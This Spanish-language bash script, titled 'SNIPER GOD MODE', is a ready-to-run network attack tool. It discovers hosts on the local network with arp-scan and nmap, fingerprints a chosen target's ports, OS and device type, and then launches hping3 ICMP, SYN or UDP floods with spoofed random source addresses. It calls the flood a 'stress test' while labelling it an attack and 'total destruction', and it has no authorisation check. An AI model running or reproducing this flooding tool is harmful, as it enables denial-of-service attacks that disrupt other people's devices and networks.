#!/bin/bash

# ==========================================
# SNIPER GOD MODE - REFRESH EDITION
# Autor: BLEXS
# Mejoras: Opción de Reescanear (Refresh) sin salir
# ==========================================

RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

# 1. ROOT CHECK
if [ "$EUID" -ne 0 ]; then 
    echo -e "${RED}[!] Error: Necesitas sudo.${NC}"
    exit 1
fi

# 2. CHECKLIST DE SISTEMA
echo -e "${BLUE}=========================================${NC}"
echo -e "${BLUE}⚙️  VERIFICANDO ARSENAL${NC}"
DEPENDENCIES=(arp-scan nmap hping3 bc)
UPDATE_DONE=false

for tool in "${DEPENDENCIES[@]}"; do
    echo -ne "   [*] Buscando $tool... "
    if ! command -v "$tool" &> /dev/null; then
        echo -e "${YELLOW}INSTALANDO${NC}"
        if [ "$UPDATE_DONE" = false ]; then apt-get update -qq; UPDATE_DONE=true; fi
        apt-get install -y "$tool" > /dev/null 2>&1
    else
        echo -e "${GREEN}[✔] OK${NC}"
    fi
done
echo -e "${GREEN}Sistemas listos. Iniciando...${NC}"
sleep 1

# Trap para salir
trap_ctrl_c() {
    echo -e "\n${RED}[!] Deteniendo procesos...${NC}"
    if [ -n "$HPING_PID" ]; then kill "$HPING_PID" 2>/dev/null; fi
    rm -f "/tmp/targets.txt" "/tmp/deep_scan.txt" 2>/dev/null
    tput cnorm
    echo -e "${GREEN}Script finalizado.${NC}"
    exit 0
}
trap trap_ctrl_c SIGINT

# --- BUCLE EXTERNO (SELECCIÓN DE INTERFAZ) ---
while true; do
    clear
    echo -e "${BLUE}=========================================${NC}"
    echo -e "${BLUE}🎛️  SELECTOR DE INTERFAZ${NC}"
    
    AVAILABLE_IFACES=$(ip -o link show | awk -F': ' '{print $2}' | grep -v "lo")
    i=1
    declare -A IFACE_MAP
    
    for iface in $AVAILABLE_IFACES; do
        IP_ADDR=$(ip -o -f inet addr show dev "$iface" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
        [ -z "$IP_ADDR" ] && IP_ADDR="Sin IP (Inactiva)"
        
        COLOR=$GREEN
        if [[ "$IP_ADDR" == *"Sin IP"* ]]; then COLOR=$RED; fi
        
        echo -e "    [$i] ${COLOR}$iface${NC} \t($IP_ADDR)"
        IFACE_MAP[$i]=$iface
        ((i++))
    done
    echo ""
    echo -e "    [Q] ${RED}Salir${NC}"
    
    DEFAULT_IFACE=$(ip route | grep default | awk '{print $5}' | head -n 1)
    read -p "Selecciona NÚMERO (Enter para $DEFAULT_IFACE): " SELECTION
    
    if [[ "$SELECTION" == "q" ]] || [[ "$SELECTION" == "Q" ]]; then exit 0; fi

    if [ -z "$SELECTION" ]; then IFACE=$DEFAULT_IFACE
    elif [[ "$SELECTION" =~ ^[0-9]+$ ]] && [ -n "${IFACE_MAP[$SELECTION]}" ]; then IFACE=${IFACE_MAP[$SELECTION]}
    else IFACE=$SELECTION; fi

    # Validación de IP
    MY_IP=$(ip -o -f inet addr show dev "$IFACE" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
    if [ -z "$MY_IP" ]; then
        echo -e "\n${RED}[!] ERROR: La interfaz $IFACE no tiene IP.${NC}"
        read -p "Presiona Enter para intentar otra..."
        continue
    fi

    # --- BUCLE INTERNO (ESCÁNER Y SELECCIÓN) ---
    while true; do
        clear
        echo -e "${BLUE}🔭 ESCANEANDO RED ($IFACE)...${NC}"
        HOSTS_FILE="/tmp/targets.txt"
        
        # Intento 1: ARP-SCAN
        arp-scan --localnet --interface="$IFACE" --ignoredups --retry=3 > "$HOSTS_FILE" 2>/dev/null
        COUNT=$(grep -c -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        
        # Intento 2: NMAP (Fallback)
        if [ "$COUNT" -eq 0 ]; then
            echo -e "${YELLOW}[!] ARP silencioso. Activando modo profundo (Nmap)...${NC}"
            SUBNET=$(ip -o -f inet addr show dev "$IFACE" | awk '{print $4}' | head -n1)
            nmap -sn -n "$SUBNET" | grep "Nmap scan report" | awk '{print $5 " 00:00:00:00:00:00 (Desconocido-Nmap)"}' > "$HOSTS_FILE"
            COUNT=$(grep -c -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        fi

        # Mostrar Lista
        declare -a IP_LIST
        declare -a VENDOR_LIST
        c=1

        echo ""
        echo -e "${GREEN} # | IP                  | FABRICANTE${NC}"
        echo "---------------------------------------------------------"

        if [ "$COUNT" -eq 0 ]; then
            echo -e "${RED}   [!] No se encontraron dispositivos.${NC}"
        else
            while read -r line; do
                if [[ "$line" =~ ([0-9]{1,3}\.){3}[0-9]{1,3} ]]; then
                    IP=$(echo "$line" | awk '{print $1}')
                    VENDOR=$(echo "$line" | cut -f3-)
                    
                    IP_LIST[$c]=$IP
                    VENDOR_LIST[$c]=$VENDOR

                    printf "${CYAN}[%d]${NC} | %-19s | %s\n" "$c" "$IP" "${VENDOR:0:30}"
                    ((c++))
                fi
            done < <(grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        fi
        echo "---------------------------------------------------------"

        # --- MENÚ DE ACCIÓN (AQUÍ ESTÁ LA MEJORA) ---
        echo ""
        echo -e "Opciones:"
        echo -e "  [r] ${YELLOW}🔄 Refrescar / Reescanear${NC}"
        echo -e "  [m] ${BLUE}🔙 Volver al Menú de Interfaces${NC}"
        echo -e "  [q] ${RED}🚪 Salir${NC}"
        echo ""
        read -p "🎯 Selecciona NÚMERO del objetivo u OPCIÓN: " TARGET_INDEX

        # Lógica de navegación
        if [[ "$TARGET_INDEX" == "q" || "$TARGET_INDEX" == "Q" ]]; then exit 0; fi
        if [[ "$TARGET_INDEX" == "m" || "$TARGET_INDEX" == "M" ]]; then TARGET_INDEX="MENU"; break; fi # Rompe bucle interno
        if [[ "$TARGET_INDEX" == "r" || "$TARGET_INDEX" == "R" ]]; then continue; fi # Reinicia bucle interno (Reescanea)

        # Validación de número
        if [[ "$TARGET_INDEX" =~ ^[0-9]+$ ]] && [ "$TARGET_INDEX" -lt "$c" ] && [ "$TARGET_INDEX" -gt 0 ]; then
            TARGET_IP=${IP_LIST[$TARGET_INDEX]}
            TARGET_VENDOR=${VENDOR_LIST[$TARGET_INDEX]}
            break # Rompe el bucle interno para ir al ataque
        else
            echo -e "${RED}[!] Selección inválida.${NC}"
            sleep 1; continue
        fi
    done

    # Si eligió volver al menú (m), reiniciamos el bucle externo
    if [ "$TARGET_INDEX" == "MENU" ]; then continue; fi

    # --- FASE 4: IDENTIDAD Y ATAQUE ---
    clear
    echo -e "${YELLOW}[*] Extrayendo identidad de $TARGET_IP...${NC}"
    
    PORTS="21,22,80,443,445,5353,62078,32400,8080"
    nmap -n -Pn -sS -sV --version-light --script=nbstat,smb-os-discovery -p "$PORTS" -e "$IFACE" -T4 "$TARGET_IP" > /tmp/deep_scan.txt 2>/dev/null

    OPEN_PORTS=$(grep "open" /tmp/deep_scan.txt | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//')
    [ -z "$OPEN_PORTS" ] && OPEN_PORTS="Ninguno"
    
    HOSTNAME=$(grep -i "NetBIOS name:" /tmp/deep_scan.txt | cut -d: -f2 | sed 's/ //g')
    [ -z "$HOSTNAME" ] && HOSTNAME="Desconocido"

    CONCLUSION="Dispositivo"
    ICONO="❓"
    if [[ "$OPEN_PORTS" == *"62078"* ]]; then CONCLUSION="iPhone / iPad"; ICONO="📱";
    elif [[ "$OPEN_PORTS" == *"5353"* ]] && [[ "$TARGET_VENDOR" == *"Apple"* ]]; then CONCLUSION="Apple Device"; ICONO="🍏";
    elif [[ "$OPEN_PORTS" == *"445"* ]] && [[ "$HOSTNAME" != "Desconocido" ]]; then CONCLUSION="PC Windows"; ICONO="💻";
    elif [[ "$OPEN_PORTS" == *"80"* ]]; then CONCLUSION="Servidor Web/Router"; ICONO="🌐";
    fi

    echo ""
    echo -e "${GREEN}=========================================${NC}"
    echo -e "🎯 IP:          $TARGET_IP"
    echo -e "📦 Fabricante:  $TARGET_VENDOR"
    echo -e "🏷️  Host:        ${CYAN}$HOSTNAME${NC}"
    echo -e "🧠 Deducción:   $ICONO ${CYAN}$CONCLUSION${NC}"
    echo -e "${GREEN}=========================================${NC}"

    # --- MENÚ DE ATAQUE ---
    echo ""
    read -p "💣 ¿Iniciar STRESS TEST? (s/n): " CONFIRM
    
    if [[ "$CONFIRM" != "s" ]]; then 
        continue # Vuelve al inicio del bucle externo (Interfaz)
        # O si prefieres volver a escanear, podrías reestructurar, pero lo estándar es volver al inicio.
    fi

    echo -e "\n${RED}🔥 ARSENAL SNIPER (MODO DIOS)${NC}"
    echo "  [1] ICMP Flood (Ping Flood)"
    echo "  [2] SYN Flood (Puerto 80 - Web)"
    echo "  [3] UDP Flood (Puerto 53 - DNS)"
    echo "  [4] ULTRA RANDOM (Destrucción Total)"
    read -p "Opción [1-4]: " OPT

    CMD=""
    case $OPT in
        1) CMD="hping3 --icmp --flood --rand-source $TARGET_IP" ;;
        2) CMD="hping3 -S -p 80 --flood --rand-source $TARGET_IP" ;;
        3) CMD="hping3 --udp -p 53 --flood --rand-source $TARGET_IP" ;;
        4) CMD="hping3 -S --flood --rand-source -d 120 --rand-dest -I $IFACE $TARGET_IP" ;;
        *) echo "Opción inválida"; sleep 1; continue ;;
    esac

    # Iniciar Ataque
    $CMD > /dev/null 2>&1 &
    HPING_PID=$!
    tput civis; clear

    echo -e "${RED}🚀 ATAQUE EN CURSO -> $TARGET_IP${NC}"
    echo -e "${YELLOW}Presiona Ctrl+C para DETENER y SALIR.${NC}"
    echo "--------------------------------------------------"

    # Monitor Visual
    if [ -f "/sys/class/net/$IFACE/statistics/tx_bytes" ]; then
        RX_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
        PKT_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
    else
        echo "Error: No se pueden leer estadísticas." && kill "$HPING_PID" && exit 1
    fi
    START_TIME=$(date +%s)

    while kill -0 $HPING_PID 2>/dev/null; do
        RX_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
        PKT_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
        
        BPS=$((RX_NOW - RX_PREV))
        PPS=$((PKT_NOW - PKT_PREV))
        
        if command -v bc &> /dev/null; then
            MBPS=$(echo "scale=2; $BPS / 1024 / 1024" | bc)
        else
            MBPS=$((BPS / 1024 / 1024))
        fi

        ELAPSED=$(( $(date +%s) - START_TIME ))
        RX_PREV=$RX_NOW
        PKT_PREV=$PKT_NOW

        echo -e "\033[4A" 
        echo -e "⏱️  Tiempo:      ${CYAN}${ELAPSED}s${NC}        "
        echo -e "💣 Paquetes/seg: ${RED}${PPS} pps${NC}           "
        echo -e "📉 Tráfico/seg:  ${YELLOW}${MBPS} MB/s${NC}        "
        echo -e "🖥️  Estado:       ${GREEN}EN EJECUCIÓN [PID: $HPING_PID]${NC}"
        sleep 1
    done
done
